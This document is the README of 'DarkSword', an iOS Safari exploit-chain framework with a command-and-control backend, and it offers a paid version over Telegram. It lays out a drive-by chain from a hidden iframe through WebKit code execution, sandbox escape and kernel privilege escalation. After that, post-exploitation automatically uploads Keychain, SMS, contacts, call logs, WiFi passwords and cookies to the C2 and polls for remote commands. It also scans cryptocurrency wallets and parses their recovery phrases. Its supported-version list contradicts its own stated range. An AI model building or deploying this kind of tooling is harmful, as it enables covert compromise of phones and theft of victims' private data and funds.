# DarkSword Red Team Framework

DarkSword is a red team penetration testing framework based on an iOS WebKit exploit chain, supporting Remote Code Execution (RCE) and Privilege Escalation for iOS versions 18.4 - 18.7.

> **⚠️ Disclaimer**: This tool is for authorized security testing and research purposes only. Ensure you have legal authorization for the target system before use. Unauthorized use may violate laws and regulations.

## Get Complete PRO Project

To obtain the complete PRO version and technical support, please contact via Telegram: [https://t.me/xiangnan123456](https://t.me/xiangnan123456) <!--(Technical Support Fee: 5000 USDT)-->

## Features

### Exploitation Capabilities
| Capability | Description |
|-----|------|
| **Remote Code Execution (RCE)** | Execute arbitrary JavaScript code on iOS devices via WebKit vulnerabilities |
| **Sandbox Escape** | Break out of iOS application sandbox restrictions |
| **Privilege Escalation** | Acquire root-level system privileges |
| **Data Exfiltration** | Steal iCloud data, Keychain, photos, contacts, SMS, etc. |
| **File Operations** | Access and manipulate the device file system |

### Backend Management System
A complete management backend built with FastAPI + Vue 3, providing:

- **Dashboard**: Real-time statistics and monitoring
- **Device Management**: Manage infected iOS devices
- **Access Logs**: Record device access logs
- **Command Execution**: Send execution commands to devices
- **Data Management**: View exfiltrated data and files
- **User Management**: Administrator privilege management

## System Showcase

### Home Dashboard
![Home](exhibit/首页.png)

### Device Management
![Device Management](exhibit/设备管理.png)

### Access Logs
![Access Logs](exhibit/访问日志.png)

### Data Management
![Data Management](exhibit/数据管理.png)

### Command Execution
![Command Execution](exhibit/命令执行.png)

## Installation

```bash
git clone https://github.com/coruna19980101/darksword.git
cd darksword
pip install -e .
```

## Quick Start

### Start Exploit Server
```bash
darksword serve
```

Access via Safari on the iOS device: `http://<Your_IP>:8080/`

### Start Management Backend
```bash
cd admin
python -m uvicorn main:app --host 0.0.0.0 --port 8000
```

Access backend: `http://localhost:8000`

Default admin account: `admin` / `admin123`

## CLI Commands

| Command | Description |
|-----|------|
| `darksword serve` | Start vulnerability delivery HTTP server |
| `darksword sync` | Sync payload files from GitHub |
| `darksword list` | List locally available payloads |
| `darksword info` | Display exploit chain info and CVE details |
| `darksword sync-kexploit` | Sync kernel exploit files (Objective-C) |

### serve Command Options

```bash
darksword serve -H 0.0.0.0 -p 8080
darksword serve -p 8443 --c2-host https://your-c2.com/payload
```

- `-H, --host`: Listening address (Default: 0.0.0.0)
- `-p, --port`: Listening port (Default: 8080)
- `--c2-host`: Custom C2 server address
- `--redirect`: Redirect URL post-exploitation

## Complete Exploit Flow

### Stage 1: Vulnerability Delivery

```
iOS Device accesses http://<C2_Server_IP>:8080/
        │
        ▼
┌───────────────────────────────┐
│  index.html (Landing Page)    │
│  └─ Create hidden iframe      │
│     └─ Load frame.html        │
└───────────────────────────────┘
        │
        ▼
┌───────────────────────────────┐
│  frame.html                   │
│  └─ Dynamically inject        │
│     rce_loader.js             │
└───────────────────────────────┘
```

### Stage 2: Remote Code Execution (RCE)

```
┌───────────────────────────────┐
│  rce_loader.js                │
│  ├─ Detect iOS Version        │
│  │  ├─ iOS 18.6.x → Load      │
│  │  │    rce_worker_18.6.js   │
│  │  │    rce_module_18.6.js   │
│  │  └─ Other versions → Load  │
│  │       rce_worker_18.4.js   │
│  │       rce_module.js        │
│  ├─ Create WebWorker          │
│  ├─ Trigger dlopen vuln       │
│  ├─ Execute RCE module code   │
│  └─ Inject shellcode          │
└───────────────────────────────┘
        │
        ▼
┌───────────────────────────────┐
│  rce_module.js /              │
│  rce_module_18.6.js           │
│  ├─ WebKit exploitation       │
│  ├─ JIT engine vulnerability  │
│  ├─ Acquire code execution    │
│  └─ Execute arbitrary JS code │
└───────────────────────────────┘
```

### Stage 3: Sandbox Escape

```
┌───────────────────────────────┐
│  sbx0_main_18.4.js /          │
│  sbx1_main.js                 │
│  ├─ Exploit sandbox vuln      │
│  ├─ Break app sandbox limits  │
│  └─ Acquire higher-level      │
│     file access               │
└───────────────────────────────┘
```

### Stage 4: Privilege Escalation (PE)

```
┌───────────────────────────────┐
│  pe_main.js                   │
│  ├─ Kernel exploitation       │
│  ├─ Bypass ASLR protection    │
│  ├─ Exploit KTRR vulnerability│
│  ├─ Acquire kernel R/W access │
│  └─ Escalate to root privs    │
└───────────────────────────────┘
```

### Stage 5: Post-Exploitation

```
┌───────────────────────────────┐
│  post_exploit.js (New)        │
│  ├─ Automated Data Exfil      │
│  │  ├─ Keychain database      │
│  │  ├─ Contacts               │
│  │  ├─ SMS                    │
│  │  ├─ Call History           │
│  │  ├─ WiFi Passwords         │
│  │  └─ Cookies                │
│  ├─ Upload data to C2 server  │
│  ├─ Command polling (Every 5s)│
│  │  └─ GET /cmd?device_uuid   │
│  └─ Execute cmd & return res  │
│     └─ POST /cmd_result       │
└───────────────────────────────┘
```

### Complete Flowchart

```
iOS Safari accesses exploit link
        │
        ▼
┌───────────────────────────────┐     ┌───────────────────────┐
│  1. index.html                │     │                       │
│     └─ Load frame.html        │     │                       │
└───────────────────────────────┘     │                       │
        │                             │                       │
        ▼                             │                       │
┌───────────────────────────────┐     │                       │
│  2. rce_loader.js             │     │                       │
│     └─ Load RCE module based  │     │                       │
│        on iOS version         │     │                       │
└───────────────────────────────┘     │                       │
        │                             │                       │
        ▼                             │                       │
┌───────────────────────────────┐     │                       │
│  3. rce_module.js             │     │                       │
│     └─ Acquire remote code    │     │                       │
│        execution privileges   │     │                       │
└───────────────────────────────┘     │                       │
        │                             │                       │
        ▼                             │                       │
┌───────────────────────────────┐     │                       │
│  4. sbx_main.js               │     │                       │
│     └─ Sandbox escape         │     │                       │
└───────────────────────────────┘     │                       │
        │                             │                       │
        ▼                             │                       │
┌───────────────────────────────┐     │                       │
│  5. pe_main.js                │     │                       │
│     └─ Escalate to root       │     │                       │
└───────────────────────────────┘     │                       │
        │                             │                       │
        ▼                             │                       │
┌───────────────────────────────┐     │   Management Backend  │
│  6. post_exploit.js           │────▶│   ┌───────────────┐   │
│     ├─ Auto exfiltrate data   │     │   │ Data Mgmt Tab │   │
│     ├─ Upload to C2 server    │     │   └───────────────┘   │
│     └─ Command polling/exec   │     │   ┌───────────────┐   │
└───────────────────────────────┘     │   │ Device Mgmt   │   │
        │                             │   └───────────────┘   │
        ▼                             │   ┌───────────────┐   │
┌───────────────────────────────┐     │   │ Cmd Execution │   │
│  C2 Server (8080)             │     │   └───────────────┘   │
│  ├─ /upload → Receive data    │     └───────────────────────┘
│  ├─ /cmd → Return pending cmd │
│  └─ /cmd_result → Receive res │
└───────────────────────────────┘
```

## Data Exfiltration Flow Details

### Exfiltrated Data Types

| Data Type | Path | Description |
|---------|------|------|
| **Keychain DB** | `/private/var/Keychains/keychain-2.db` | System keychain, containing passwords, certs, and keys stored by all apps |
| **Contacts** | `/private/var/mobile/Library/AddressBook/AddressBook.sqlitedb` | Contact information |
| **SMS** | `/private/var/mobile/Library/SMS/sms.db` | SMS message records |
| **Call History** | `/private/var/mobile/Library/CallHistoryDB/CallHistory.storedata` | Call logs |
| **WiFi Passwords** | `/private/var/preferences/com.apple.wifi.known-networks.plist` | Saved WiFi passwords |
| **Cookies** | `/private/var/mobile/Library/Cookies/Cookies.binarycookies` | Browser Cookies |

### Data Upload Flow

```
Local files on iOS device
        │
        ▼
Read file contents
        │
        ▼
Base64 encoding
        │
        ▼
POST /upload (JSON format)
        │
        ▼
{
  "deviceUUID": "Device unique ID",
  "category": "Data type (keychain/contacts/sms, etc.)",
  "path": "Original file path",
  "description": "Description info",
  "data": "Base64 encoded file content"
}
        │
        ▼
C2 Server saves to exfil/ directory
        │
        ▼
Write to exfil_data table in DB
        │
        ▼
Display data list in Management Backend
```

## Command Execution Flow Details

### Supported Command Types

| Command | Description | Parameters |
|-----|------|------|
| `wallet.scan <type> <bundle_id>` | Scan specified wallet | Wallet type, App Bundle ID |
| `file.read <path>` | Read file content | File path |
| `file.list <path>` | List directory contents | Directory path |
| `system.info` | Get system info | None |
| `keychain.dump` | Dump Keychain | None |

### Command Execution Flow

```
Create command in Management Backend
        │
        ▼
Write to commands table (status=pending)
        │
        ▼
iOS device polls GET /cmd?device_uuid=xxx
        │
        ▼
Server returns pending command
        │
        ▼
iOS device executes command
        │
        ▼
POST /cmd_result
        │
        ▼
{
  "id": "Command ID",
  "output": "Command execution output",
  "status": "completed/failed"
}
        │
        ▼
Update status in commands table
        │
        ▼
Display execution result in Management Backend
```

## Supported Digital Wallets

### Keychain Storage (High Feasibility)

| Wallet | Bundle ID | Blockchain |
|-----|-----------|-------|
| MetaMask | io.metamask | Ethereum/BSC/Polygon |
| Trust Wallet | com.trustwallet.app | Multi-chain |
| Coinbase Wallet | org.coinbase.wallet | Ethereum |
| imToken | org.consenlabs.tokens | Multi-chain |
| TokenPocket | com.tokenpocket.wallet | Multi-chain |
| AlphaWallet | io.stormbird.wallet | Ethereum |

### Sandbox Storage (Medium Feasibility)

| Wallet | Bundle ID | Blockchain |
|-----|-----------|-------|
| MathWallet | com.mathwallet | Multi-chain |
| TronLink | org.tronlink.wallet | Tron |
| ONTO | com.onto.wallet | Multi-chain |
| Bitpie | com.bitpie.wallet | Multi-chain |
| Huobi Wallet | com.huobi.wallet | Multi-chain |
| Phantom | app.phantom | Solana |
| Keplr | com.keplr.wallet | Cosmos |
| Cosmostation | com.cosmostation.wallet | Cosmos |

## Project Structure

```
DarkSword/
├── admin/                    # Management Backend
│   ├── frontend/            # Vue 3 Frontend
│   │   ├── src/
│   │   │   ├── views/       # Page Components
│   │   │   │   ├── Dashboard.vue      # Dashboard
│   │   │   │   ├── Devices.vue        # Device Mgmt
│   │   │   │   ├── DeviceDetail.vue   # Device Details
│   │   │   │   ├── Logs.vue           # Access Logs
│   │   │   │   ├── Exfil.vue          # Data Mgmt
│   │   │   │   ├── Wallets.vue        # Digital Wallets
│   │   │   │   ├── Keychain.vue       # Keychain Viewer
│   │   │   │   ├── WiFi.vue           # WiFi Passwords
│   │   │   │   ├── Contacts.vue       # Contacts
│   │   │   │   ├── SMS.vue            # SMS Records
│   │   │   │   ├── Calls.vue          # Call Logs
│   │   │   │   ├── Photos.vue         # Photo Mgmt
│   │   │   │   ├── FileBrowser.vue    # File Browser
│   │   │   │   ├── CommandHistory.vue # Command History
│   │   │   │   ├── CommandScripts.vue # Command Scripts
│   │   │   │   ├── Settings.vue       # System Settings
│   │   │   │   ├── Audit.vue          # Audit Logs
│   │   │   │   ├── Notifications.vue  # Notifications
│   │   │   │   └── Users.vue          # User Mgmt
│   │   │   ├── stores/      # Pinia State Mgmt
│   │   │   ├── utils/       # Utility Functions
│   │   │   ├── router/      # Router Config
│   │   │   └── App.vue      # Main App Component
│   │   └── package.json
│   ├── routers/             # FastAPI Routers
│   │   ├── auth.py          # Auth router
│   │   ├── logs.py          # Logs router
│   │   ├── devices.py       # Devices router
│   │   ├── exfil.py         # Exfil router
│   │   ├── wallets.py       # Wallets router
│   │   ├── commands.py      # Commands router
│   │   ├── settings.py      # Settings router
│   │   ├── audit.py         # Audit router
│   │   └── notifications.py # Notifications router
│   ├── main.py              # Backend entry point
│   ├── auth.py              # Auth module
│   ├── database.py          # Database models
│   └── schemas.py           # Pydantic models
├── darksword/               # Python Core Module
│   ├── cli.py               # CLI entry point
│   ├── server.py            # HTTP server
│   ├── payloads.py          # Payload management
│   └── config.py            # Config management
├── payloads/                # Web Exploit Payloads
│   ├── index.html           # Landing page
│   ├── frame.html           # Hidden iframe
│   ├── rce_loader.js        # RCE loader
│   ├── rce_module.js        # RCE module (iOS 18.4-18.5)
│   ├── rce_module_18.6.js   # RCE module (iOS 18.6+)
│   ├── rce_worker_18.4.js   # WebWorker (iOS 18.4-18.5)
│   ├── rce_worker_18.6.js   # WebWorker (iOS 18.6+)
│   ├── sbx0_main_18.4.js    # Sandbox escape
│   ├── sbx1_main.js         # Sandbox escape
│   ├── pe_main.js           # Privilege escalation
│   └── post_exploit.js      # Post-exploitation (New)
├── kexploit/                # Kernel exploit files
├── templates/               # Landing page templates
├── exfil/                   # Stolen data storage directory
├── 展示/                     # System Screenshots
├── darksword.db             # SQLite database
├── pyproject.toml
└── README.md
```

## Database Table Structures

### devices
| Field | Type | Description |
|-----|------|------|
| id | INTEGER | Primary Key |
| device_uuid | VARCHAR(100) | Device Unique ID |
| first_seen | DATETIME | First Seen Time |
| last_seen | DATETIME | Last Seen Time |
| ip | VARCHAR(50) | IP Address |
| user_agent | VARCHAR(500) | User Agent |
| status | VARCHAR(20) | Status (active/offline) |
| os_version | VARCHAR(50) | iOS Version |
| device_model | VARCHAR(100) | Device Model |
| chipset | VARCHAR(100) | Chipset |
| jailbroken | VARCHAR(10) | Jailbreak Status |
| exploit_status | VARCHAR(20) | Exploit Status |
| last_command_time | DATETIME | Last Command Time |

### logs
| Field | Type | Description |
|-----|------|------|
| id | INTEGER | Primary Key |
| timestamp | DATETIME | Timestamp |
| ip | VARCHAR(50) | IP Address |
| method | VARCHAR(10) | Request Method |
| path | VARCHAR(500) | Request Path |
| status_code | INTEGER | Status Code |
| content_length | INTEGER | Content Length |
| user_agent | VARCHAR(500) | User Agent |
| log_type | VARCHAR(20) | Log Type (ios/request/exfil) |
| device_uuid | VARCHAR(100) | Device UUID |

### exfil_data
| Field | Type | Description |
|-----|------|------|
| id | INTEGER | Primary Key |
| device_uuid | VARCHAR(100) | Device UUID |
| category | VARCHAR(50) | Data Category (keychain/contacts, etc.) |
| path | VARCHAR(500) | Original Path |
| description | VARCHAR(200) | Description |
| file_path | VARCHAR(500) | Local Storage Path |
| file_size | INTEGER | File Size |
| uploaded_at | DATETIME | Upload Time |

### commands
| Field | Type | Description |
|-----|------|------|
| id | INTEGER | Primary Key |
| device_uuid | VARCHAR(100) | Device UUID |
| command | TEXT | Command Content |
| status | VARCHAR(20) | Status (pending/exec/completed/failed) |
| output | TEXT | Execution Output |
| created_at | DATETIME | Creation Time |
| executed_at | DATETIME | Execution Time |

## API Endpoint List

### Authentication
| Method | Path | Description |
|-----|------|------|
| POST | `/api/auth/login` | User login |

### Logs
| Method | Path | Description |
|-----|------|------|
| GET | `/api/logs` | Get logs list |
| GET | `/api/logs/stats` | Get statistics |
| DELETE | `/api/logs/batch` | Batch delete |
| DELETE | `/api/logs/clear` | Clear logs |

### Devices
| Method | Path | Description |
|-----|------|------|
| GET | `/api/devices` | Get devices list |
| GET | `/api/devices/{uuid}` | Get device details |
| GET | `/api/devices/{uuid}/logs` | Get device logs |
| GET | `/api/devices/{uuid}/exfil` | Get device exfil data |
| DELETE | `/api/devices/{uuid}` | Delete device |

### Data Exfiltration
| Method | Path | Description |
|-----|------|------|
| GET | `/api/exfil` | Get exfil data list |
| GET | `/api/exfil/{id}` | Get data details |
| GET | `/api/exfil/{id}/download` | Download file |
| DELETE | `/api/exfil/{id}` | Delete data |
| GET | `/api/exfil/keychain` | Keychain data |
| GET | `/api/exfil/wifi` | WiFi data |
| GET | `/api/exfil/contacts` | Contacts |
| GET | `/api/exfil/sms` | SMS |
| GET | `/api/exfil/calls` | Call history |
| GET | `/api/exfil/photos` | Photos |
| GET | `/api/exfil/files` | Files |

### Wallets
| Method | Path | Description |
|-----|------|------|
| GET | `/api/wallets/types` | Get wallet types |
| GET | `/api/wallets` | Get wallets data |
| GET | `/api/wallets/stats` | Statistics |
| GET | `/api/wallets/{id}` | Wallet details |
| GET | `/api/wallets/{id}/download` | Download file |
| GET | `/api/wallets/mnemonic/{id}` | Parse mnemonic phrase |
| POST | `/api/wallets/scan` | Scan wallets |
| DELETE | `/api/wallets/{id}` | Delete data |

### Commands
| Method | Path | Description |
|-----|------|------|
| POST | `/api/commands` | Create command |
| GET | `/api/commands` | Get commands list |
| POST | `/api/commands/{id}/retry` | Retry command |
| DELETE | `/api/commands/{id}` | Delete command |

### Settings
| Method | Path | Description |
|-----|------|------|
| GET | `/api/settings` | Get settings |
| PUT | `/api/settings` | Update settings |

### Audit
| Method | Path | Description |
|-----|------|------|
| GET | `/api/audit` | Get audit logs |

### Notifications
| Method | Path | Description |
|-----|------|------|
| GET | `/api/notifications` | Get notifications list |
| PUT | `/api/notifications/{id}` | Mark as read |

## Supported iOS Versions

- iOS 18.4
- iOS 18.5
- iOS 18.6
- iOS 18.6.1
- iOS 18.6.2
- iOS 18.7
- iOS 26.0
- iOS 26.0.1
- iOS 26.1
- iOS 26.2
- iOS 26.3
- iOS 26.4
- iOS 26.5

## References

- [Google Threat Intelligence - DarkSword iOS Exploit Chain](https://cloud.google.com/blog/topics/threat-intelligence/darksword-ios-exploit-chain)
- [DarkSword-RCE GitHub](https://github.com/htimesnine/DarkSword-RCE)
- [darksword-kexploit GitHub](https://github.com/opa334/darksword-kexploit)

## License

MIT License - For educational and authorized security testing purposes only.
